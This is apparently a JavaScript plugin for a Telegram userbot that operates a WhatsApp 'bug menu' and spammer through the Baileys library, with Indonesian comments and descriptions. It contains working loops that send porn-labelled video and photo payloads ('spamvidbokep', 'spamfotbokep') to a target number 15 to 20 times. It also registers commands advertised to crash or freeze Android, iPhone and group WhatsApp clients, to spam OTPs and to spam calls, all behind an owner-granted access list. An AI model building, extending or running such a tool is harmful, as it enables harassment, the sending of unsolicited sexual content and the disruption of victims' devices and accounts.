        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA SPAMDESAH] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(5000, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
      if (!sent) throw lastErr || new Error('SPAMDESAH_GAGAL_KIRIM')
    } finally {
      try { global.gc?.() } catch {}
    }
  })
}

async function spamvidbokep(sock, target) {
  if (!sock) throw new Error('SOCK_TIDAK_DITEMUKAN')

  // GANTI URL / DATA VIDEO DI SINI JIKA PERLU
  const VIDEO_PAYLOAD = {
    videoMessage: {
      url: 'https://mmg.whatsapp.net/v/t62.7161-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true',
      mimetype: 'video/mp4',
      caption: '',
      fileSha256: 'UXAnqE96XbhJlQygSerag2w5bciGYC64Efc0WOKqliM=',
      fileLength: '1048576',
      seconds: 30,
      mediaKey: '9mFMlLURejQjclsJGUOKPQoncF+TV/YgJVVHZjbhyu8=',
      fileEncSha256: 'TWduFNUwLQ4uzTqCUexEr4bpZzdQBHVGPjndvnuiq6g=',
      directPath: '/v/t62.7161-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0',
      mediaKeyTimestamp: '1787748957',
      height: 720,
      width: 1280
    }
  }

  return runWithSockJob(sock, target, async () => {
    const amount = 15
    let sent = 0
    let lastErr = null

    try {
      for (let i = 0; i < amount; i++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        try {
          await relayWithGuard(sock, target, VIDEO_PAYLOAD)
          sent++
          console.log(`[WA SPAMVIDBOKEP] SEND ${i + 1}/${amount} SUCCESS`)
        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA SPAMVIDBOKEP] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(1000, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
      if (!sent) throw lastErr || new Error('SPAMVIDBOKEP_GAGAL_KIRIM')
    } finally {
      try { global.gc?.() } catch {}
    }
  })
}

async function spamfotbokep(sock, target) {
  if (!sock) throw new Error('SOCK_TIDAK_DITEMUKAN')

  // GANTI URL / DATA FOTO DI SINI JIKA PERLU
  const PHOTO_PAYLOAD = {
    imageMessage: {
      url: 'https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true',
      mimetype: 'image/jpeg',
      caption: '',
      fileSha256: 'UXAnqE96XbhJlQygSerag2w5bciGYC64Efc0WOKqliM=',
      fileLength: '128399',
      height: 1080,
      width: 1080,
      mediaKey: '9mFMlLURejQjclsJGUOKPQoncF+TV/YgJVVHZjbhyu8=',
      fileEncSha256: 'TWduFNUwLQ4uzTqCUexEr4bpZzdQBHVGPjndvnuiq6g=',
      directPath: '/o1/v/t24/f2/m239/AQPIIZjK4-SGNj_q-t7JycEFP7AeMU8Hdn2iTYVU3anoB9x042PAzsryyTMP2qluf4BX3O3wjU4uswCab9ChlBR-GrjCNDKL0Wo09WIg9w?ccb=9-4&oh=01_Q5Aa5QG3bhjIBdl8rVtK_Deok3IGxElZF_Qg89B-4Wuhy27uTQ&oe=6AB64F32&_nc_sid=e6ed6c',
      mediaKeyTimestamp: '1787748957'
    }
  }

  return runWithSockJob(sock, target, async () => {
    const amount = 20
    let sent = 0
    let lastErr = null

    try {
      for (let i = 0; i < amount; i++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        try {
          await relayWithGuard(sock, target, PHOTO_PAYLOAD)
          sent++
          console.log(`[WA SPAMFOTBOKEP] SEND ${i + 1}/${amount} SUCCESS`)
        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA SPAMFOTBOKEP] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(900, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
      if (!sent) throw lastErr || new Error('SPAMFOTBOKEP_GAGAL_KIRIM')
    } finally {
      try { global.gc?.() } catch {}
    }
  })
}

const INCOMING_WASENDER_COMMANDS = Object.freeze({
  bugmenu,
  wamenu: bugmenu,
  listsender: listSender,
  senderlist: listSender,
  wasender: listSender,
  // Android
  xynerx: cmdXynerx,
  xoya: cmdXoya,
  xzeus: cmdXzeus,
  xbugs: cmdXbugs,
  xkill: cmdXkill,
  // iPhone
  qexon: cmdQexon,
  xios: cmdXios,
  xkilios: cmdXkilios,
  xbruce: cmdXbruce,
  // Group
  xkillgc: cmdXkillgc,
  killgc: cmdXkillgc,
  xbanindo: cmdXbanindo,
  xfrezegc: cmdXfrezegc,
  xfcgc: cmdXfcgc,
  xblankgc: cmdXblankgc,
  // Spammer
  spamotp: cmdSpamOtp,
  otpspam: cmdSpamOtp,
  spamcall: cmdSpamCall,
  spamdesah: cmdSpamDesah,
  spamvidbokep: cmdSpamVidBokep,
  spamfotbokep: cmdSpamFotBokep
})

function parseIncomingWasender(text = '', prefixes = []) {
  const rawText = String(text || '').trim()
  if (!rawText) return null

  const prefixList = [...new Set(
    (Array.isArray(prefixes) ? prefixes : [prefixes])
      .map((x) => String(x ?? ''))
  )].sort((a, b) => b.length - a.length)

  if (!prefixList.length) prefixList.push('')

  for (const prefix of prefixList) {
    let body = rawText
    if (prefix) {
      if (!rawText.startsWith(prefix)) continue
      body = rawText.slice(prefix.length).trim()
    }

    if (!body) continue
    const match = body.match(/^(\S+)(?:\s+([\s\S]*))?$/)
    const command = String(match?.[1] || '').toLowerCase()
    if (!INCOMING_WASENDER_COMMANDS[command]) continue

    return {
      prefix,
      command,
      rawArgs: String(match?.[2] || '').trim(),
      args: String(match?.[2] || '').trim()
        ? String(match?.[2] || '').trim().split(/\s+/)
        : []
    }
  }

  return null
}

async function handleIncomingWasender(baseCtx = {}) {
  if (globalThis[ACTIVE_MODULE_KEY] && globalThis[ACTIVE_MODULE_KEY] !== MODULE_INSTANCE) return
  captureManager(baseCtx)
  const msg = baseCtx?.msg
  if (!msg || msg?.isOutgoing === true || msg?.out === true) return

  const ownerId = ownerIdFrom(baseCtx)
  if (!ownerId) return

  const text = String(msg?.text || msg?.rawText || '').trim()
  if (!text) return

  let prefixes = ['']
  try {
    if (typeof baseCtx?.manager?.prefixes === 'function') {
      const loaded = await baseCtx.manager.prefixes(ownerId)
      if (Array.isArray(loaded) && loaded.length) prefixes = loaded
    }
  } catch {}

  const parsed = parseIncomingWasender(text, prefixes)
  if (!parsed) return

  const handler = INCOMING_WASENDER_COMMANDS[parsed.command]
  if (typeof handler !== 'function') return

  let hydratedSender = msg?.sender || baseCtx?.sender || null
  if (!hydratedSender && typeof msg?.getCompleteSender === 'function') {
    try { hydratedSender = await msg.getCompleteSender() } catch {}
  }

  const senderId = telegramId(hydratedSender?.id) || telegramId(msg?.senderId)
  if (senderId && senderId === ownerId) return

  const ctx = {
    ...baseCtx,
    chat: msg?.chat || baseCtx?.chat,
    sender: hydratedSender,
    senderId,
    prefixes,
    prefix: parsed.prefix,
    command: parsed.command,
    rawArgs: parsed.rawArgs,
    args: parsed.args
  }

  if (!hasWaAccess(ctx)) return

  try {
    return await handler(ctx)
  } catch (error) {
    console.warn(
      `[WA INCOMING ${parsed.command}] owner=${ownerId}: ${String(error?.message || error)}`
    )
  }
}

syncFeatureDefaultsWithAccessStore(true)

export default async function register({ registry }) {
  syncFeatureDefaultsWithAccessStore(true)
  globalThis[ACTIVE_MODULE_KEY] = MODULE_INSTANCE
  const rt = runtime()

  if (!(globalThis[USERBOT_READY_HOOKS_KEY] instanceof Map)) {
    globalThis[USERBOT_READY_HOOKS_KEY] = new Map()
  }
  globalThis[USERBOT_READY_HOOKS_KEY].delete('wasender')

  globalThis[USERBOT_READY_HOOKS_KEY].set('wasender-capture-manager', (payload = {}) => {
    if (payload?.manager) rt.manager = payload.manager
    const uid = Number(payload?.userId || payload?.self?.id || payload?.client?.self?.id || 0)
    if (uid > 0) {
      rt.ownedUsers.add(uid)
      ensureOwnerSendersStarted(uid, 'userbot-ready-reconnect').catch((error) => {
        console.warn(`[WA READY RECONNECT] owner=${uid}: ${error?.message || error}`)
      })
    }
  })

  const previousModuleInstance = rt.moduleInstance
  const isHotReload = Boolean(
    (previousModuleInstance && previousModuleInstance !== MODULE_INSTANCE) ||
    (!previousModuleInstance && (rt.sockets.size > 0 || rt.bootstrapped))
  )
  rt.moduleInstance = MODULE_INSTANCE

  for (const timer of rt.reconnectTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.reconnectTimers.clear()
  rt.reconnectAttempts.clear()

  for (const timer of rt.stableTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.stableTimers.clear()
  rt.conflictAttempts.clear()

  for (const timer of rt.connectTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.connectTimers.clear()

  for (const timer of rt.pairingTimers.values()) {
    try { clearTimeout(timer) } catch {}
  }
  rt.pairingTimers.clear()

  if (isHotReload) {
    const keys = [...rt.sockets.keys()]
    for (const key of keys) {
      const row = rt.sockets.get(key)
      if (row) row.manualDelete = true
      await closeSocket(key, {
        reason: 'WASENDER_HOT_RELOAD'
      }).catch(() => {})
    }

    rt.starts.clear()
    rt.bootstrapped = false

    console.log(
      `[WA SENDER HOT RELOAD] cleanup=${keys.length} socket lama • restart tersimpan bertahap`
    )
  }

  registry.onIncoming(handleIncomingWasender, {
    name: 'wasender-access-incoming'
  })

  if (isHotReload && rt.ownedUsers.size > 0) {
    ;(async () => {
      for (const uid of [...rt.ownedUsers]) {
        await ensureOwnerSendersStarted(uid, 'hot-reload-reconnect').catch(() => {})
      }
    })().catch(() => {})
  }

  registry.register(['addakses'], (ctx) => ownerOnlyIgnored(ctx, addAccess), {
    title: 'Add Akses WA Sender',
    description: 'Owner only: reply pesan user lalu addakses. Target diambil otomatis dari reply.',
    usage: '{prefix}addakses (reply pesan user)',
    category: 'WhatsApp',
    emoji: 'check'
  })

  registry.register(['delakses'], (ctx) => ownerOnlyIgnored(ctx, delAccess), {
    title: 'Del Akses WA Sender',
    description: 'Owner only: hapus akses via reply, @username, atau ID.',
    usage: '{prefix}delakses @username',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['addgroup'], (ctx) => ownerOnlyIgnored(ctx, addGroup), {
    title: 'Add Group WA Sender',
    description: 'Owner only: ketik addgroup langsung di group. ID group diambil otomatis.',
    usage: '{prefix}addgroup',
    category: 'WhatsApp',
    emoji: 'check'
  })

  registry.register(['delgroup'], (ctx) => ownerOnlyIgnored(ctx, delGroup), {
    title: 'Del Group WA Sender',
    description: 'Owner only: hapus akses WASender untuk sebuah group.',
    usage: '{prefix}delgroup',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['bugmenu', 'wamenu'], (ctx) => accessAllowed(ctx, bugmenu), {
    title: 'Bug Menu',
    description: 'Menu WhatsApp sender dan daftar fitur.',
    usage: '{prefix}bugmenu',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['addsender'], (ctx) => ownerOnlyIgnored(ctx, addSender), {
    title: 'Add Sender',
    description: 'Hubungkan nomor WhatsApp dengan pairing code Baileys.',
    usage: '{prefix}addsender 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['delsender', 'killsender', 'removesender'], (ctx) => ownerOnlyIgnored(ctx, delSender), {
    title: 'Del Sender',
    description: 'Logout, disconnect, dan hapus session WhatsApp sender.',
    usage: '{prefix}delsender 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['listsender', 'senderlist', 'wasender'], (ctx) => accessAllowed(ctx, listSender), {
    title: 'List Sender',
    description: 'Lihat sender WhatsApp tersimpan dan status koneksinya.',
    usage: '{prefix}listsender',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['aktif'], (ctx) => ownerOnlyIgnored(ctx, cmdAktifFitur), {
    title: 'Aktifkan Fitur Bug',
    description: 'Owner only: aktifkan fitur bug tertentu agar bisa digunakan.',
    usage: '{prefix}aktif <nama_fitur>',
    category: 'WhatsApp',
    emoji: 'check'
  })

  registry.register(['block'], (ctx) => ownerOnlyIgnored(ctx, cmdBlockFitur), {
    title: 'Block Fitur Bug',
    description: 'Owner only: nonaktifkan/maintenance fitur bug tertentu.',
    usage: '{prefix}block <nama_fitur>',
    category: 'WhatsApp',
    emoji: 'cancel'
  })

  registry.register(['listcmd'], (ctx) => ownerOnlyIgnored(ctx, cmdListCmd), {
    title: 'List CMD Fitur Bug',
    description: 'Owner only: lihat daftar fitur bug yang aktif maupun yang di-block.',
    usage: '{prefix}listcmd',
    category: 'WhatsApp',
    emoji: 'list'
  })

  // --- BUGS ANDROID MENU ---
  registry.register(['xynerx'], (ctx) => accessAllowed(ctx, cmdXynerx), {
    title: 'Xynerx',
    description: 'Bug khusus Android: Delay Invisible Hard.',
    usage: '{prefix}xynerx 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xoya'], (ctx) => accessAllowed(ctx, cmdXoya), {
    title: 'Xoya',
    description: 'Bug khusus Android: Sticker Stuck Andro.',
    usage: '{prefix}xoya 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xzeus'], (ctx) => accessAllowed(ctx, cmdXzeus), {
    title: 'Xzeus',
    description: 'Bug khusus Android: Combo Delay x Stuck.',
    usage: '{prefix}xzeus 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xbugs'], (ctx) => accessAllowed(ctx, cmdXbugs), {
    title: 'XBugs',
    description: 'Bug khusus Android: Invisible Delay Andro.',
    usage: '{prefix}xbugs 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xkill'], (ctx) => accessAllowed(ctx, cmdXkill), {
    title: 'XKill',
    description: 'Bug khusus Android: Invisible Delay Andro.',
    usage: '{prefix}xkill 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'refresh'
  })

  // --- BUGS IPHONE MENU ---
  registry.register(['qexon'], (ctx) => accessAllowed(ctx, cmdQexon), {
    title: 'Qexon',
    description: 'Bug khusus iPhone: Proto Depth Crash iOS.',
    usage: '{prefix}qexon 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['xios'], (ctx) => accessAllowed(ctx, cmdXios), {
    title: 'Xios',
    description: 'Bug khusus iPhone: Invisible Freeze iOS.',
    usage: '{prefix}xios 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['xkilios'], (ctx) => accessAllowed(ctx, cmdXkilios), {
    title: 'Xkilios',
    description: 'Bug khusus iPhone: Kill Crash iOS.',
    usage: '{prefix}xkilios 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'status'
  })

  registry.register(['xbruce'], (ctx) => accessAllowed(ctx, cmdXbruce), {
    title: 'Xbruce',
    description: 'Bug khusus iPhone: Bruce Force iOS.',
    usage: '{prefix}xbruce 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'status'
  })

  // --- BUGS GROUP MENU ---
  registry.register(['xkillgc', 'killgc'], (ctx) => accessAllowed(ctx, cmdXkillgc), {
    title: 'XkillGC',
    description: 'Bug Group: Delay x Freeze x Stuck.',
    usage: '{prefix}xkillgc https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xbanindo'], (ctx) => accessAllowed(ctx, cmdXbanindo), {
    title: 'Xbanindo',
    description: 'Bug Group: Ban Indo Group.',
    usage: '{prefix}xbanindo https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xfrezegc'], (ctx) => accessAllowed(ctx, cmdXfrezegc), {
    title: 'XfrezeGC',
    description: 'Bug Group: Freeze Delay Group.',
    usage: '{prefix}xfrezegc https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xfcgc'], (ctx) => accessAllowed(ctx, cmdXfcgc), {
    title: 'XfcGC',
    description: 'Bug Group: Force Close Group.',
    usage: '{prefix}xfcgc https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['xblankgc'], (ctx) => accessAllowed(ctx, cmdXblankgc), {
    title: 'XblankGC',
    description: 'Bug Group: Blank Crash Group.',
    usage: '{prefix}xblankgc https://chat.whatsapp.com/xxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  // --- SPAMMER MENU ---
  registry.register(['spamotp', 'otpspam'], (ctx) => accessAllowed(ctx, cmdSpamOtp), {
    title: 'Spam OTP',
    description: 'Kirim spam OTP ke nomor target.',
    usage: '{prefix}spamotp 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'rocket'
  })

  registry.register(['spamcall'], (ctx) => accessAllowed(ctx, cmdSpamCall), {
    title: 'Spam Call',
    description: 'Kirim spam call WhatsApp ke nomor target.',
    usage: '{prefix}spamcall 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['spamdesah'], (ctx) => accessAllowed(ctx, cmdSpamDesah), {
    title: 'Spam Desah',
    description: 'Kirim spam audio desah ke nomor target.',
    usage: '{prefix}spamdesah 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['spamvidbokep'], (ctx) => accessAllowed(ctx, cmdSpamVidBokep), {
    title: 'Spam VidBokep',
    description: 'Kirim spam video ke nomor target.',
    usage: '{prefix}spamvidbokep 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })

  registry.register(['spamfotbokep'], (ctx) => accessAllowed(ctx, cmdSpamFotBokep), {
    title: 'Spam FotBokep',
    description: 'Kirim spam foto ke nomor target.',
    usage: '{prefix}spamfotbokep 628xxxxxxxxxx',
    category: 'WhatsApp',
    emoji: 'sender'
  })
}
